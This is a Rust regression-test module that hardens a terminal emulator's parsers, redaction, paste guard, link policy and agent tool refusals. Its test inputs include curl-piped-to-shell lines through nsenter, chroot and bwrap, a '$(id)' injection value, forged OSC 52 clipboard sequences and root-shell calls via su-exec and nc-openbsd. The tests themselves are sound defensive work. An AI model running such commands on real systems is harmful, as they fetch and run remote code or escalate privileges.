//! Proof/depth round 29: hostile/false-ready seams rounds
//! 2-28 left behind (partial scroll reversal, forged string
//! payloads, unknown OSC 99 kinds, forged bidi counters,
//! grid resync, vt SGR blink/frame clears, kitty alternate
//! keys, forged SGR states, RIS pointer shape, secret-name
//! alignment, paste exec wrappers, second heredoc, macro
//! shadow past the lookup cap, session-id link params,
//! executable extensions, mux sibling shrinkage, ssh agent
//! socket spellings, short refused-tool subcommands, remote
//! host shape, stale exit code, tmux field spacing, terminfo
//! %c C1 controls, cast OSC52 audit
//! tail, JSON missing comma, asciicast header JSON,
//! persistence trailing backslash, scrollback fold
//! expansion/evicted prefixes, history merge truncation
//! duplicates, session-diff overflow, fish garbage `when:`,
//! regex case-insensitive POSIX kinds). Seeded tests first,
//! verified failing on the proof-28 tree, then fixed
//! fail-closed. Chief-calls are listed in the commit body.
//! Secret-shaped fixtures are built at runtime from parts,
//! never committed as literals.

#[cfg(test)]
mod tests {
    fn secret() -> String {
        ["correct", "horse", "battery"].concat()
    }

    #[test]
    fn proof29_damage_partial_scroll_reversal_exposed_strip() {
        use crate::damage::{DamageRect, DamageTracker, FramePlan};
        // Scroll up 2 then down 1: net dy=-1, but the top
        // row was exposed by the reversal and a net copy
        // would resurrect stale content there.
        let mut t = DamageTracker::new(10, 10);
        let _ = t.plan_frame();
        let region = DamageRect::new(0, 0, 10, 10);
        t.mark_scroll(region, -2);
        t.mark_scroll(region, 1);
        let plan = t.plan_frame();
        let rects = match &plan {
            FramePlan::ScrollThenRects { rects, .. } => rects.clone(),
            FramePlan::Rects(rects) => rects.clone(),
            FramePlan::Full => return,
            FramePlan::Clean => panic!("clean plan after scrolls"),
        };
        assert!(
            rects.iter().any(|r| r.y == 0),
            "top row not repainted: {rects:?}"
        );
        assert!(
            rects.iter().any(|r| r.bottom() == 10),
            "bottom row not repainted: {rects:?}"
        );
        // Symmetric: down 2 then up 1 exposes the bottom.
        let mut t = DamageTracker::new(10, 10);
        let _ = t.plan_frame();
        t.mark_scroll(region, 2);
        t.mark_scroll(region, -1);
        let plan = t.plan_frame();
        let rects = match &plan {
            FramePlan::ScrollThenRects { rects, .. } => rects.clone(),
            FramePlan::Rects(rects) => rects.clone(),
            FramePlan::Full => return,
            FramePlan::Clean => panic!("clean plan after scrolls"),
        };
        assert!(
            rects.iter().any(|r| r.bottom() == 10),
            "bottom row not repainted: {rects:?}"
        );
        assert!(
            rects.iter().any(|r| r.y == 0),
            "top row not repainted: {rects:?}"
        );
    }

    #[test]
    fn proof29_vt_string_payload_forged_terminators() {
        use crate::vt::{Sequence, SequenceKind};
        // A forged Title record spanning an embedded OSC 52
        // smuggled the clipboard sequence as title payload;
        // an unterminated string exposed a payload at all.
        let forged = |end: usize| Sequence {
            kind: SequenceKind::Title,
            start: 0,
            end,
            final_byte: None,
            private_marker: None,
            intermediates: vec![],
            osc_command: Some(0),
            osc_subform: None,
            truncated: false,
        };
        let input = b"\x1b]0;a\x07\x1b]52;c;eQ==\x07";
        assert!(forged(input.len()).string_payload(input).is_empty());
        let input = b"\x1b]0;title";
        assert!(forged(input.len()).string_payload(input).is_empty());
        let input = b"\x1b]0;a\x18b\x07";
        assert!(forged(input.len()).string_payload(input).is_empty());
        // A scanner-shaped title still exposes its payload.
        let input = b"\x1b]0;title\x07";
        assert_eq!(forged(input.len()).string_payload(input), b"0;title");
    }

    #[test]
    fn proof29_host_osc99_unknown_payload_kind() {
        use crate::host_osc::NotificationAssembler;
        // Unknown p= kinds completed a pending notification
        // exactly like known non-text kinds (proof26).
        let mut a = NotificationAssembler::new();
        assert!(a.feed_osc99("i=x:d=0;Title").is_none());
        assert!(a.feed_osc99("i=x:p=banana:d=1;ignored").is_none());
        let mut a = NotificationAssembler::new();
        assert!(a.feed_osc99("i=x:d=0;Title").is_none());
        assert!(a.feed_osc99("i=x:p=TITLE:d=1;ignored").is_none());
        // Known non-text final still completes (proof26).
        let mut a = NotificationAssembler::new();
        assert!(a.feed_osc99("i=x:d=0;Title").is_none());
        assert!(a.feed_osc99("i=x:p=icon:d=1;ignored").is_some());
    }

    #[test]
    fn proof29_bidi_forged_counters_not_display_safe() {
        use crate::bidi_guard::BidiReport;
        // Counters claiming overrides/invisibles with no
        // findings read as display-safe.
        let report = BidiReport {
            explicit_controls: 1,
            overrides: 1,
            invisibles: 1,
            max_depth: 1,
            findings: vec![],
            truncated: false,
            ..Default::default()
        };
        assert!(!report.is_display_safe());
        assert!(BidiReport::default().is_display_safe());
    }

    #[test]
    fn proof29_grid_codec_aborted_sequences_resync() {
        use crate::grid_codec::Grid;
        // An ESC aborting a CSI/OSC was consumed as part of
        // it: the real sequence leaked or swallowed text.
        let row = |line: &str| -> String {
            Grid::from_lines(&[line], 10)
                .cells
                .iter()
                .map(|c| c.ch)
                .collect::<String>()
                .trim_end()
                .to_string()
        };
        assert_eq!(row("\x1b[\x1b[31mX"), "X");
        assert_eq!(row("\x1b]0;t\x1b[31mX\x07Y"), "XY");
        assert_eq!(row("\x1b[31\x18X"), "X");
    }

    #[test]
    fn proof29_vt_sgr_rapid_blink_and_frame_clear() {
        use crate::vt::{parse_sgr, scan, SgrAttribute};
        // Proof28 split 5/6 and 51/52 in sgr_state; the vt
        // decoder still conflated blink and missed 54.
        let attrs = |s: &[u8]| parse_sgr(s, &scan(s).sequences[0]);
        assert_ne!(attrs(b"\x1b[5m"), attrs(b"\x1b[6m"));
        assert_eq!(attrs(b"\x1b[54m"), vec![SgrAttribute::Clear(54)]);
    }

    #[test]
    fn proof29_keyboard_alternate_functional_codepoints() {
        use crate::keyboard::{decode_report, encode_report, KeyMods, KeyReport, KittyFlags};
        // Shifted/base-layout alternates are text keys; the
        // functional exception (Escape 27, Insert 57348)
        // admitted them as alternates.
        let mut report = KeyReport::new('a' as u32, KeyMods::NONE);
        report.shifted = Some(27);
        assert!(encode_report(
            &report,
            KittyFlags::REPORT_ALL_KEYS.union(KittyFlags::REPORT_ALTERNATE_KEYS),
        )
        .is_none());
        assert!(decode_report(b"\x1b[97:27u").is_none());
        assert!(decode_report(b"\x1b[97::57348u").is_none());
        // A real shifted alternate still round-trips.
        assert!(decode_report(b"\x1b[97:65u").is_some());
    }

    #[test]
    fn proof29_sgr_transition_forged_both_flags() {
        use crate::color_quantize::ColorDepth;
        use crate::sgr_state::{transition, Attrs, TransitionKind};
        // Forged both-flags states render as rapid/encircled
        // (encode precedence) but transition diffed the raw
        // structs, emitting a non-exact incremental.
        let rapid = Attrs {
            rapid_blink: true,
            ..Default::default()
        };
        let both = Attrs {
            blink: true,
            rapid_blink: true,
            ..Default::default()
        };
        let t = transition(rapid, both, ColorDepth::Truecolor);
        assert_eq!(t.kind, TransitionKind::NoChange, "{t:?}");
        let encircled = Attrs {
            encircled: true,
            ..Default::default()
        };
        let both = Attrs {
            framed: true,
            encircled: true,
            ..Default::default()
        };
        let t = transition(encircled, both, ColorDepth::Truecolor);
        assert_eq!(t.kind, TransitionKind::NoChange, "{t:?}");
    }

    #[test]
    fn proof29_session_full_reset_pointer_shape() {
        use crate::profiles::{ProfileKind, ResolvedProfile};
        use crate::session::TabSession;
        // RIS reset modes/progress/host colours but left an
        // OSC 22 pointer shape installed.
        let profile = ResolvedProfile {
            kind: ProfileKind::Bash,
            program: "/bin/sh".to_string(),
            args: Vec::new(),
        };
        let mut tab = TabSession::spawn(
            ProfileKind::Bash,
            Some(profile),
            std::path::Path::new("/"),
            80,
            24,
        );
        tab.feed_output(b"\x1b]22;text\x07");
        assert_eq!(tab.pointer_shape.as_deref(), Some("text"));
        tab.feed_output(b"\x1bc");
        assert_eq!(tab.pointer_shape, None);
    }

    #[test]
    fn proof29_secret_name_alignment() {
        use crate::command_analytics::contains_secret_marker;
        use crate::env_model::name_looks_secret;
        use crate::redact::redact;
        // Each surface knew names the others leaked.
        assert!(name_looks_secret("ENCRYPTIONKEY"));
        assert!(name_looks_secret("ACCESSKEY"));
        let v = secret();
        assert!(redact(&format!("RECOVERY_PHRASE={v}")).total() > 0);
        assert!(redact("PIN=123456").total() > 0);
        for cmd in [
            format!("export ENCRYPTIONKEY={v}"),
            format!("export ACCESSKEY={v}"),
            format!("export RECOVERY_PHRASE={v}"),
            "export PIN=123456".to_string(),
        ] {
            assert!(contains_secret_marker(&cmd), "{cmd}");
        }
        // Neighbours stay unredacted.
        assert!(!name_looks_secret("MONKEY"));
        assert_eq!(redact("SPIN=123456").total(), 0);
    }

    #[test]
    fn proof29_paste_exec_wrappers() {
        use crate::paste_guard::{analyze_paste, FindingKind};
        // nsenter/chroot/bwrap run the following word as a
        // command (agent already refuses them); a download
        // piped through them read as a mere argument.
        for text in [
            "curl https://example.invalid/x | nsenter -t 1 -m sh\n",
            "curl https://example.invalid/x | chroot / sh\n",
            "curl https://example.invalid/x | bwrap --ro-bind / / sh\n",
        ] {
            let report = analyze_paste(text, false);
            assert!(
                report
                    .findings
                    .iter()
                    .any(|f| f.kind == FindingKind::DownloadPipeShell),
                "{text:?}: {:?}",
                report.findings
            );
        }
    }

    #[test]
    fn proof29_snippets_second_heredoc() {
        use crate::drop_quote::ShellDialect;
        use crate::snippets::{expand, Snippet};
        // Only the first heredoc delimiter on a line was
        // tracked; a placeholder in the second heredoc body
        // expanded quoted-but-live.
        let s = Snippet::new("h", "cat <<A <<B\na\nA\n${x}\nB").unwrap();
        assert!(expand(&s, &[("x", "$(id)")], Some(ShellDialect::Posix)).is_err());
        // After both heredocs close, expansion is fine.
        let s = Snippet::new("h", "cat <<A <<B\na\nA\nb\nB\necho ${x}").unwrap();
        assert!(expand(&s, &[("x", "hi")], Some(ShellDialect::Posix)).is_ok());
    }

    #[test]
    fn proof29_macro_shadow_past_lookup_cap() {
        use crate::keybindings::{default_bindings, Action, Binding, Chord};
        use crate::macro_plan::{validate_set, MacroConflict, MacroPlan, MacroStep};
        // validate_set examines every binding (proof23) via
        // lookup, whose 8192 examined cap (proof28) hid a
        // shadow at index 8192.
        let first = default_bindings()[0];
        let dummy = Binding {
            action: Action::NewTab,
            chord: Chord::parse("Ctrl+Alt+F12").unwrap(),
        };
        assert_ne!(dummy.chord, first.chord);
        let mut bindings = vec![dummy; 8192];
        bindings.push(first);
        let plan = MacroPlan {
            name: "shadow".into(),
            trigger: Some(first.chord),
            steps: vec![MacroStep::Text("x".into())],
            total_text_bytes: 1,
            total_delay_ms: 0,
            submits_command: false,
            warnings: Vec::new(),
        };
        let conflicts = validate_set(&[plan], &bindings);
        assert!(
            conflicts
                .iter()
                .any(|c| matches!(c, MacroConflict::ShadowsBinding { .. })),
            "{conflicts:?}"
        );
    }

    #[test]
    fn proof29_link_session_id_params() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        // JSESSIONID/PHPSESSID are session credentials; the
        // path-param form has no ?/# at all.
        for uri in [
            "https://example.com/app?JSESSIONID=abcd1234",
            "https://example.com/app;jsessionid=abcd1234",
            "https://example.com/app?PHPSESSID=abcd1234",
        ] {
            let plan = plan_link_open(uri, "");
            assert_eq!(plan.verdict, Verdict::ConfirmFirst, "{uri}");
            assert!(plan.risks.contains(&Risk::TokenLikeParameter), "{uri}");
        }
    }

    #[test]
    fn proof29_link_executable_extensions() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        // Agent refuses these script extensions; link policy
        // opened them (file and https download alike).
        for uri in [
            "file:///tmp/x.lua",
            "https://example.com/x.mjs",
            "file:///tmp/x.tcl",
            "file:///tmp/x.awk",
            "https://example.com/x.cjs",
            "file:///tmp/x.pyz",
        ] {
            let plan = plan_link_open(uri, "");
            assert_eq!(plan.verdict, Verdict::ConfirmFirst, "{uri}");
            assert!(plan.risks.contains(&Risk::FileExecutableOrNetwork), "{uri}");
        }
    }

    #[test]
    fn proof29_mux_split_sibling_shrinkage() {
        use crate::mux_layout::{parse_layout, split_pane, Dir};
        // Relayout shrank a sibling pane below the minimum
        // while target/new panes passed the check.
        let mut root = parse_layout("100x10,0,0{90x10,0,0,0,2x10,91,0,1,6x10,94,0,2}").unwrap();
        assert!(split_pane(&mut root, 0, Dir::Horizontal, 3, 5).is_err());
    }

    #[test]
    fn proof29_ssh_forward_agent_bare_socket() {
        use crate::ssh_config::{audit, parse, resolve, ResolveContext};
        // A bare relative socket name / env spelling enables
        // forwarding like a path with a slash (proof6).
        let ctx = ResolveContext {
            local_user: "remy".into(),
            local_host: "laptop".into(),
            home_dir: "/home/remy".into(),
        };
        for value in ["agent.sock", "${SSH_AUTH_SOCK}"] {
            let report = parse(&format!("Host x\n    ForwardAgent {value}\n"));
            let eff = resolve(&report.config, "x", &ctx);
            assert!(
                audit(&eff).iter().any(|r| r.code == "agent-forwarding"),
                "{value}"
            );
        }
        let report = parse("Host x\n    ForwardAgent no\n");
        let eff = resolve(&report.config, "x", &ctx);
        assert!(!audit(&eff).iter().any(|r| r.code == "agent-forwarding"));
    }

    #[test]
    fn proof29_agent_short_refused_subcommands() {
        use crate::agent::{AgentApi, AgentPermissions};
        // The hyphenated-subcommand rule required a 3+ char
        // head, so su-exec (a real exec wrapper) planned.
        let mut api = AgentApi::empty(AgentPermissions {
            can_execute: true,
            ..AgentPermissions::default()
        });
        for program in ["su-exec", "nc-openbsd"] {
            let err = api
                .run_argv(program, &["root".into(), "sh".into()], None, true, 0)
                .expect_err("refused tool planned");
            assert!(err.contains("refusing"), "{program}: {err}");
        }
    }

    #[test]
    fn proof29_remote_host_shape() {
        use crate::remote_session::parse_target;
        // Charset-only host validation accepted non-hosts
        // link policy rejects (proof3/proof28 label shape).
        assert!(parse_target("999.999.999.999").is_err());
        assert!(parse_target(&format!("{}.example", "a".repeat(64))).is_err());
        assert!(parse_target("a.-b.example").is_err());
        assert!(parse_target("a.b-.example").is_err());
        assert!(parse_target("host.example").is_ok());
        assert!(parse_target("192.168.0.1").is_ok());
        assert!(parse_target("my_alias").is_ok());
    }

    #[test]
    fn proof29_shell_last_exit_code_unknown() {
        use crate::shell_integration::ShellIntegration;
        // A finished command with unknown exit surfaced the
        // previous command's code in the status bar.
        let mut si = ShellIntegration::new();
        si.on_osc("133;A", 0, 0);
        si.on_osc("133;C", 1, 0);
        si.on_osc("133;D;1", 2, 0);
        assert_eq!(si.last_exit_code(), Some(1));
        si.on_osc("133;A", 3, 0);
        si.on_osc("133;C", 4, 0);
        si.on_osc("133;A", 5, 0);
        assert_eq!(si.last_exit_code(), None);
    }

    #[test]
    fn proof29_tmux_doubled_space_fields() {
        use crate::tmux_control::parse_line;
        // Empty fields were filtered before arity counting,
        // so a doubled separator was a second spelling.
        assert!(parse_line("%window-add  @1").is_err());
        assert!(parse_line("%begin  1 2 0").is_err());
        assert!(parse_line("%window-add @1 ").is_err());
        assert!(parse_line("%window-add @1").is_ok());
        assert!(parse_line("%begin 1 2 0").is_ok());
    }

    #[test]
    fn proof29_terminfo_percent_c_c1_controls() {
        use crate::terminfo::expand;
        // %c refused C0/DEL (proof27) but minted C1 CSI/OSC/ST.
        for value in [0x80i64, 0x9b, 0x9c, 0x9d, 0x9f] {
            assert!(expand(b"%p1%c", &[value]).is_err(), "{value:#x}");
        }
        assert_eq!(expand(b"%p1%c", &[65]).unwrap(), vec![65]);
    }

    #[test]
    fn proof29_cast_osc52_audit_tail_unaudited() {
        use crate::cast_playback::{PlaybackPlan, PlaybackPolicy, MAX_EVENT_DATA_BYTES};
        use crate::recording::{CastEvent, EventKind};
        // An OSC52 past the per-event scan cap was neither
        // counted nor marked unaudited: the payload count
        // claimed completeness it did not have.
        let data = format!(
            "{}\x1b]52;c;eA==\x07",
            "a".repeat(MAX_EVENT_DATA_BYTES + 16)
        );
        let events = vec![CastEvent {
            time_ms: 0,
            kind: EventKind::Output,
            data,
        }];
        let plan = PlaybackPlan::build(&events, PlaybackPolicy::default());
        assert!(
            plan.audit.osc52_payloads > 0 || plan.audit.osc52_unaudited_events > 0,
            "{:?}",
            plan.audit
        );
    }

    #[test]
    fn proof29_profile_import_json_missing_comma() {
        use crate::profile_import::import_windows_terminal;
        // The object parser accepted a missing comma between
        // pairs (the array parser already refused).
        let report =
            import_windows_terminal(r#"{"profiles":{"list":[{"name":"A" "commandline":"bash"}]}}"#);
        assert!(report.profiles.is_empty(), "{:?}", report.profiles.len());
        let report =
            import_windows_terminal(r#"{"profiles":{"list":[{"name":"A","commandline":"bash"}]}}"#);
        assert_eq!(report.profiles.len(), 1);
    }

    #[test]
    fn proof29_recording_header_malformed_json_values() {
        use crate::recording::parse_asciicast;
        // Unknown/nested header fields were captured raw:
        // malformed JSON parsed as a valid cast.
        assert!(parse_asciicast("{\"version\":2,\"width\":80,\"height\":24,\"x\":@@@}\n").is_err());
        assert!(
            parse_asciicast("{\"version\":2,\"width\":80,\"height\":24,\"env\":{\"a\":]}}\n")
                .is_err()
        );
        assert!(parse_asciicast(
            "{\"version\":2,\"width\":80,\"height\":24,\"env\":{\"TERM\":\"xterm\"},\"idle\":1.5,\"flag\":true}\n"
        )
        .is_ok());
    }

    #[test]
    fn proof29_persistence_cwd_trailing_backslash() {
        use crate::persistence::SessionState;
        // A cwd field ending in a lone backslash is a
        // spelling the writer never emits (it writes \\);
        // the title unescape already refused it.
        let text = "crabby-terminal-session 1\ntab\tbash\t/tmp\\\t\n\
                    tab\tbash\t/tmp\tgood\n";
        let state = SessionState::parse(text).unwrap();
        assert_eq!(state.tabs.len(), 1);
        assert_eq!(state.tabs[0].title, "good");
    }

    #[test]
    fn proof29_scrollback_fold_expansion_token_verify() {
        use crate::scrollback_index::{verify_candidates, ScrollbackIndex};
        // Proof21 guarded plan_query against fold-expanding
        // chars (İ -> i + combining dot); token lookup and
        // the exact-match verifier still folded to plain i.
        let mut ix = ScrollbackIndex::new();
        ix.append_line("i");
        assert!(ix.token_lines("\u{130}").is_empty());
        assert!(verify_candidates(&[0], "\u{130}", |_| Some("i".into())).is_empty());
        assert_eq!(ix.token_lines("i"), vec![0]);
    }

    #[test]
    fn proof29_scrollback_token_prefix_evicted() {
        use crate::scrollback_index::ScrollbackIndex;
        // token_prefix_count counted evicted tokens with no
        // live postings.
        let mut ix = ScrollbackIndex::new();
        ix.append_line("error happened");
        assert_eq!(ix.token_prefix_count("err"), 1);
        ix.drop_oldest(1);
        assert!(ix.token_lines("error").is_empty());
        assert_eq!(ix.token_prefix_count("err"), 0);
    }

    #[test]
    fn proof29_history_merge_truncation_duplicates() {
        use crate::history_file::{merge, HistoryEntry, HistoryReport, MAX_COMMAND_CHARS};
        // Dedupe ran before truncation: two commands
        // differing past the cap merged as identical
        // truncated duplicates.
        let entry = |suffix: char| HistoryEntry {
            command: format!("{}{suffix}", "a".repeat(MAX_COMMAND_CHARS)),
            started_at: None,
            elapsed_secs: None,
            paths: Vec::new(),
            truncated: false,
        };
        let report = HistoryReport {
            format: None,
            entries: vec![entry('1'), entry('2')],
            malformed: 0,
            dropped_oldest: 0,
            lossy_entries: 0,
            truncated_input: false,
            ..Default::default()
        };
        let merged = merge(&[report]);
        assert_eq!(merged.len(), 1, "{:?}", merged.len());
    }

    #[test]
    fn proof29_workspace_diff_overflow_disjoint() {
        use crate::persistence::{SessionState, TabState};
        use crate::profiles::ProfileKind;
        use crate::workspace_restore::diff_sessions;
        // Past the distinct-key cap, overflow tabs were
        // assumed kept: disjoint sessions fabricated a kept
        // tab and undercounted added/removed.
        let many = |prefix: &str, n: usize| {
            SessionState::new(
                (0..n)
                    .map(|i| TabState {
                        profile: ProfileKind::Bash,
                        cwd: std::path::PathBuf::from(format!("/{prefix}/{i}")),
                        title: String::new(),
                        custom_title: false,
                    })
                    .collect(),
                0,
            )
        };
        let diff = diff_sessions(&many("cur", 8193), &many("saved", 8193));
        assert_eq!(diff.tabs_kept, 0, "{diff:?}");
        assert_eq!(diff.tabs_added, 8193);
        assert_eq!(diff.tabs_removed, 8193);
        // Nested sets still count exact (proof27).
        let diff = diff_sessions(&many("cur", 9000), &many("cur", 8500));
        assert_eq!(diff.tabs_kept, 8500);
        assert_eq!(diff.tabs_removed, 500);
        assert_eq!(diff.tabs_added, 0);
    }

    #[test]
    fn proof29_history_fish_garbage_when() {
        use crate::history_file::{parse, HistoryFormat};
        // A garbage first `when:` claimed the slot (not
        // counted malformed) and the valid duplicate was
        // charged as the malformed line.
        let report = parse(
            b"- cmd: ls\n  when: garbage\n  when: 1700000000\n",
            Some(HistoryFormat::Fish),
        );
        assert_eq!(report.entries.len(), 1);
        assert_eq!(report.entries[0].started_at, Some(1700000000));
        assert_eq!(report.malformed, 1);
    }

    #[test]
    fn proof29_regex_insensitive_posix_kinds() {
        use crate::regex::Regex;
        // (?i) tested case variants against ranges but not
        // POSIX kinds: [[:upper:]] missed 'a' and its
        // negation matched it.
        let re = Regex::new(r"(?i)[[:upper:]]", false).unwrap();
        assert!(re.search_from(&['a'], 0).is_some());
        let re = Regex::new(r"(?i)[^[:upper:]]", false).unwrap();
        assert!(re.search_from(&['a'], 0).is_none());
        let re = Regex::new(r"(?i)[[:lower:]]", false).unwrap();
        assert!(re.search_from(&['A'], 0).is_some());
        // Case-sensitive kinds unchanged.
        let re = Regex::new(r"[[:upper:]]", false).unwrap();
        assert!(re.search_from(&['a'], 0).is_none());
    }
}
